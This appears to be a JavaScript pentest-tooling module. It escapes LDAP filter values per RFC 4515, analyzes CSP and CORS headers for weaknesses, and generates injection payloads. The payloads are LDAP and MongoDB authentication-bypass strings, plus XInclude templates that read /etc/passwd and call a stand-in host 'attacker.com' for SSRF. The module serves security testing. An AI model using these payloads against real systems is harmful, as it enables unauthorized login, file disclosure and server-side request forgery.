/**
 * Injection payload generators and header analyzers.
 *
 * Authorized / defensive pentest tooling: these produce payload strings and
 * analyze response headers. They do not perform any live request or exploit.
 *
 * Covered:
 *  - ldap_injection_encode : RFC 4515 filter escaping + common bypass payloads.
 *  - nosql_injection       : MongoDB operator-injection payloads (JSON + querystring).
 *  - xinclude_payload      : XInclude file-read / SSRF templates.
 *  - csp_analyzer          : parse a Content-Security-Policy header and flag weaknesses.
 *  - cors_analyzer         : parse CORS response headers and flag misconfigurations.
 */

// ---------------------------------------------------------------------------
// 5. LDAP injection
// ---------------------------------------------------------------------------

/**
 * Escape a value for an LDAP search filter per RFC 4515. The characters that MUST
 * be escaped inside an assertion value are:
 *   \ (0x5c), * (0x2a), ( (0x28), ) (0x29), NUL (0x00)
 * Each is replaced by a backslash followed by the two-digit lowercase hex code.
 */
export function ldapFilterEscape(str) {
  let out = '';
  for (const ch of str) {
    const code = ch.codePointAt(0);
    switch (ch) {
      case '\\': out += '\\5c'; break;
      case '*':  out += '\\2a'; break;
      case '(':  out += '\\28'; break;
      case ')':  out += '\\29'; break;
      case '\0': out += '\\00'; break;
      default:
        if (code < 0x20) {
          // escape other control chars byte-wise (UTF-8)
          const utf8 = new TextEncoder().encode(ch);
          for (const b of utf8) out += '\\' + b.toString(16).padStart(2, '0');
        } else {
          out += ch;
        }
    }
  }
  return out;
}

const LDAP_BYPASS_PAYLOADS = [
  '*',
  '*)(uid=*))(|(uid=*',
  '*)(|(uid=*))',
  'admin*',
  'admin*)((|userPassword=*)',
  '*)(objectClass=*',
  ')(cn=*))\0',
  '*))%00',
  'admin)(&)',
  '*)(|(password=*))',
  '*)(|(objectclass=*))',
  'x' + ')(uid=*))(|(uid=*'
];

/**
 * LDAP injection helper.
 * @param {string} input   - the value to escape / inject
 * @param {string} variant - 'escape' | 'bypass' | 'all' (default 'all')
 * @returns {string}
 */
export function ldapInjectionEncode(input, variant = 'all') {
  const value = typeof input === 'string' ? input : '';
  const v = variant || 'all';
  const parts = [];

  if (v === 'escape' || v === 'all') {
    parts.push('// RFC 4515 escaped filter value:');
    parts.push(ldapFilterEscape(value));
    if (value) {
      parts.push('');
      parts.push('// Example filter: (uid=' + ldapFilterEscape(value) + ')');
    }
  }

  if (v === 'bypass' || v === 'all') {
    if (parts.length) parts.push('');
    parts.push('// Common LDAP injection / auth-bypass payloads:');
    for (const p of LDAP_BYPASS_PAYLOADS) parts.push(p);
  }

  return parts.join('\n');
}

// ---------------------------------------------------------------------------
// 6. NoSQL (MongoDB) injection
// ---------------------------------------------------------------------------

/**
 * MongoDB operator-injection payloads built around a field name.
 * @param {string} input   - used as the field name if `field` is not given
 * @param {string} field   - target field (default "username")
 * @param {string} variant - 'json' | 'querystring' | 'where' | 'auth' | 'all'
 * @returns {string}
 */
export function nosqlInjection(input, field, variant = 'all') {
  const f = (field && String(field).trim()) ? String(field).trim()
    : (typeof input === 'string' && input.trim()) ? input.trim()
    : 'username';
  const v = variant || 'all';
  const parts = [];

  if (v === 'json' || v === 'all') {
    parts.push('// JSON body operator injection (field="' + f + '"):');
    parts.push('{"' + f + '": {"$ne": null}}');
    parts.push('{"' + f + '": {"$ne": ""}}');
    parts.push('{"' + f + '": {"$gt": ""}}');
    parts.push('{"' + f + '": {"$regex": ".*"}}');
    parts.push('{"' + f + '": {"$in": ["admin", "administrator", "root"]}}');
    parts.push('{"' + f + '": {"$exists": true}}');
  }

  if (v === 'querystring' || v === 'all') {
    if (parts.length) parts.push('');
    parts.push('// Query-string / form operator injection:');
    parts.push(f + '[$ne]=1');
    parts.push(f + '[$ne]=');
    parts.push(f + '[$gt]=');
    parts.push(f + '[$regex]=.*');
    parts.push(f + '[$exists]=true');
  }

  if (v === 'where' || v === 'all') {
    if (parts.length) parts.push('');
    parts.push('// $where / JavaScript evaluation injection:');
    parts.push('{"$where": "this.' + f + ' == this.' + f + '"}');
    parts.push('{"$where": "sleep(5000)"}');
    parts.push("';return true;var x='");
    parts.push("';return(true);//");
  }

  if (v === 'auth' || v === 'all') {
    if (parts.length) parts.push('');
    parts.push('// Authentication bypass (login body):');
    parts.push('{"username": {"$ne": null}, "password": {"$ne": null}}');
    parts.push('{"username": {"$gt": ""}, "password": {"$gt": ""}}');
    parts.push('{"username": "admin", "password": {"$ne": "x"}}');
  }

  return parts.join('\n');
}

// ---------------------------------------------------------------------------
// 7. XInclude payloads
// ---------------------------------------------------------------------------

/**
 * XInclude file-read / SSRF payload templates. Useful where full XXE DOCTYPE is
 * blocked but the parser still processes XInclude.
 * @param {string} input - used as host for SSRF variants if `host` not given
 * @param {string} host  - SSRF callback host (default "attacker.com")
 * @param {string} path  - local file path to read (default "/etc/passwd")
 * @returns {string}
 */
export function xincludePayload(input, host, path) {
  const h = (host && String(host).trim()) ? String(host).trim()
    : (typeof input === 'string' && input.trim()) ? input.trim()
    : 'attacker.com';
  const file = (path && String(path).trim()) ? String(path).trim() : '/etc/passwd';
  const xi = 'xmlns:xi="http://www.w3.org/2001/XInclude"';

  const lines = [];
  lines.push('// XInclude file read (as text):');
  lines.push('<foo ' + xi + '><xi:include parse="text" href="file://' + file + '"/></foo>');
  lines.push('');
  lines.push('// XInclude file read (parse as XML):');
  lines.push('<foo ' + xi + '><xi:include href="file://' + file + '"/></foo>');
  lines.push('');
  lines.push('// XInclude SSRF:');
  lines.push('<foo ' + xi + '><xi:include parse="text" href="http://' + h + '/"/></foo>');
  lines.push('');
  lines.push('// XInclude with fallback (avoids parse error on missing resource):');
  lines.push('<foo ' + xi + '><xi:include parse="text" href="file://' + file + '"><xi:fallback>not found</xi:fallback></xi:include></foo>');
  lines.push('');
  lines.push('// PHP wrapper (base64 of file, where PHP is the backend):');
  lines.push('<foo ' + xi + '><xi:include parse="text" href="php://filter/convert.base64-encode/resource=' + file + '"/></foo>');

  return lines.join('\n');
}

// ---------------------------------------------------------------------------
// 8. CSP analyzer
// ---------------------------------------------------------------------------

/** Parse a CSP header value into a {directive: [sources]} map. */
function parseCsp(headerValue) {
  let v = headerValue.trim();
  // Strip a leading "Content-Security-Policy:" (or report-only) header name.
  v = v.replace(/^content-security-policy(-report-only)?\s*:\s*/i, '');
  const directives = {};
  for (const segment of v.split(';')) {
    const seg = segment.trim();
    if (!seg) continue;
    const parts = seg.split(/\s+/);
    const name = parts[0].toLowerCase();
    directives[name] = parts.slice(1);
  }
  return directives;
}

/**
 * Analyze a Content-Security-Policy header and report weaknesses.
 * @param {string} input - the CSP header value (with or without header name)
 * @returns {string}
 */
export function cspAnalyzer(input) {
  const text = (typeof input === 'string' ? input : '').trim();
  if (!text) throw new Error('Input must be a Content-Security-Policy header value');
  const directives = parseCsp(text);
  const names = Object.keys(directives);
  if (names.length === 0) throw new Error('No CSP directives found');

  const findings = [];
  const add = (sev, msg) => findings.push('[' + sev + '] ' + msg);

  const fetchDirectives = ['script-src', 'default-src', 'style-src', 'object-src', 'base-uri', 'frame-src', 'child-src', 'connect-src', 'img-src', 'font-src'];

  for (const dir of fetchDirectives) {
    const sources = directives[dir];
    if (!sources) continue;
    const joined = sources.join(' ').toLowerCase();

    if (sources.some(s => s === "'unsafe-inline'")) {
      add('HIGH', dir + " allows 'unsafe-inline' (enables inline script/style injection).");
    }
    if (sources.some(s => s === "'unsafe-eval'")) {
      add('HIGH', dir + " allows 'unsafe-eval' (enables eval()/Function-based injection).");
    }
    if (sources.some(s => s === '*')) {
      add('HIGH', dir + ' uses wildcard "*" (any host allowed).');
    }
    if (sources.some(s => s === 'data:') && (dir === 'script-src' || dir === 'default-src')) {
      add('HIGH', dir + ' allows data: URIs (script execution via data: payloads).');
    }
    if (sources.some(s => s === 'http:' || s === 'https:')) {
      add('MEDIUM', dir + ' allows an entire scheme (' + (joined.includes('http:') ? 'http:' : 'https:') + '), permitting any host on it.');
    }
    if (sources.some(s => s === "'unsafe-hashes'")) {
      add('MEDIUM', dir + " uses 'unsafe-hashes' (relaxes inline event-handler restrictions).");
    }
    if (dir === 'script-src' && /\*\.[a-z0-9.-]+/i.test(joined) && !/'nonce-|'sha(256|384|512)-/.test(joined)) {
      add('LOW', 'script-src uses a wildcard host source; verify no CDN hosts arbitrary scripts.');
    }
  }

  // Missing-directive checks
  if (!directives['default-src']) {
    add('MEDIUM', "No 'default-src' directive (unlisted resource types are unrestricted).");
  }
  if (!directives['object-src']) {
    if (!directives['default-src']) {
      add('HIGH', "No 'object-src' and no 'default-src'; plugin content (Flash/PDF) is unrestricted. Set object-src 'none'.");
    } else {
      add('MEDIUM', "No explicit 'object-src'; it falls back to default-src but best practice is object-src 'none'.");
    }
  } else if (!directives['object-src'].some(s => s === "'none'")) {
    add('MEDIUM', "'object-src' is set but not 'none'; prefer object-src 'none'.");
  }
  if (!directives['base-uri']) {
    add('MEDIUM', "No 'base-uri' directive (allows <base> tag injection to hijack relative URLs).");
  }
  if (!directives['frame-ancestors']) {
    add('LOW', "No 'frame-ancestors' directive (clickjacking protection relies on X-Frame-Options only).");
  }

  const header = [];
  header.push('// CSP Analysis - ' + names.length + ' directive(s): ' + names.join(', '));
  header.push('');
  if (findings.length === 0) {
    header.push('No obvious weaknesses detected.');
  } else {
    header.push(findings.length + ' finding(s):');
    header.push(...findings);
  }
  return header.join('\n');
}

// ---------------------------------------------------------------------------
// 9. CORS analyzer
// ---------------------------------------------------------------------------

/** Parse a block of HTTP header lines into a case-insensitive map. */
function parseHeaderBlock(text) {
  const map = {};
  for (const line of text.split(/\r?\n/)) {
    const idx = line.indexOf(':');
    if (idx === -1) continue;
    const name = line.slice(0, idx).trim().toLowerCase();
    const value = line.slice(idx + 1).trim();
    if (name) map[name] = value;
  }
  return map;
}

/**
 * Analyze CORS response headers and flag misconfigurations. To detect reflected
 * origins, include the request `Origin:` header line in the input alongside the
 * Access-Control-Allow-* response headers.
 *
 * @param {string} input - a block of HTTP header lines
 * @returns {string}
 */
export function corsAnalyzer(input) {
  const text = (typeof input === 'string' ? input : '').trim();
  if (!text) throw new Error('Input must contain HTTP headers (Access-Control-Allow-*, optionally Origin)');
  const h = parseHeaderBlock(text);

  const acao = h['access-control-allow-origin'];
  const acac = (h['access-control-allow-credentials'] || '').toLowerCase();
  const origin = h['origin'];
  const vary = (h['vary'] || '').toLowerCase();
  const credentials = acac === 'true';

  if (acao === undefined && h['origin'] === undefined) {
    throw new Error('No Access-Control-Allow-Origin header found');
  }

  const findings = [];
  const add = (sev, msg) => findings.push('[' + sev + '] ' + msg);

  if (acao === undefined) {
    add('INFO', 'No Access-Control-Allow-Origin in response (CORS not enabled, or origin not allowed).');
  } else if (acao === '*') {
    if (credentials) {
      add('CRITICAL', 'Access-Control-Allow-Origin "*" with Allow-Credentials true. Invalid per spec and dangerous; browsers block it but some clients honor it.');
    } else {
      add('MEDIUM', 'Access-Control-Allow-Origin "*" (any origin can read responses; acceptable only for public, non-credentialed data).');
    }
  } else if (acao.toLowerCase() === 'null') {
    if (credentials) {
      add('CRITICAL', 'Access-Control-Allow-Origin "null" with credentials. A sandboxed iframe / data: document can forge a null origin and read credentialed responses.');
    } else {
      add('HIGH', 'Access-Control-Allow-Origin "null" (forgeable via sandboxed iframe / data: URI).');
    }
  } else {
    // Specific origin echoed back.
    if (origin && acao === origin && credentials) {
      add('CRITICAL', 'Reflected Origin ("' + acao + '") with Allow-Credentials true. If the origin is reflected unvalidated, any site can read credentialed responses.');
    } else if (origin && acao === origin) {
      add('HIGH', 'Origin ("' + acao + '") is reflected in Access-Control-Allow-Origin. Confirm it is validated against an allowlist, not echoed.');
    } else if (credentials) {
      add('MEDIUM', 'Specific origin "' + acao + '" allowed with credentials. Ensure the allowlist cannot be bypassed (subdomains, trailing dot, regex gaps).');
    } else {
      add('INFO', 'Specific origin "' + acao + '" allowed without credentials.');
    }
    if (!vary.includes('origin') && acao !== '*') {
      add('LOW', 'Access-Control-Allow-Origin is origin-specific but "Vary: Origin" is missing (cache poisoning risk).');
    }
  }

  if (credentials && acao === '*') {
    // already covered above
  }

  const header = [];
  header.push('// CORS Analysis');
  header.push('Access-Control-Allow-Origin:      ' + (acao === undefined ? '(absent)' : acao));
  header.push('Access-Control-Allow-Credentials: ' + (acac || '(absent)'));
  if (origin !== undefined) header.push('Request Origin:                   ' + origin);
  header.push('');
  if (findings.length === 0) {
    header.push('No obvious CORS misconfiguration detected.');
  } else {
    header.push(findings.length + ' finding(s):');
    header.push(...findings);
  }
  return header.join('\n');
}
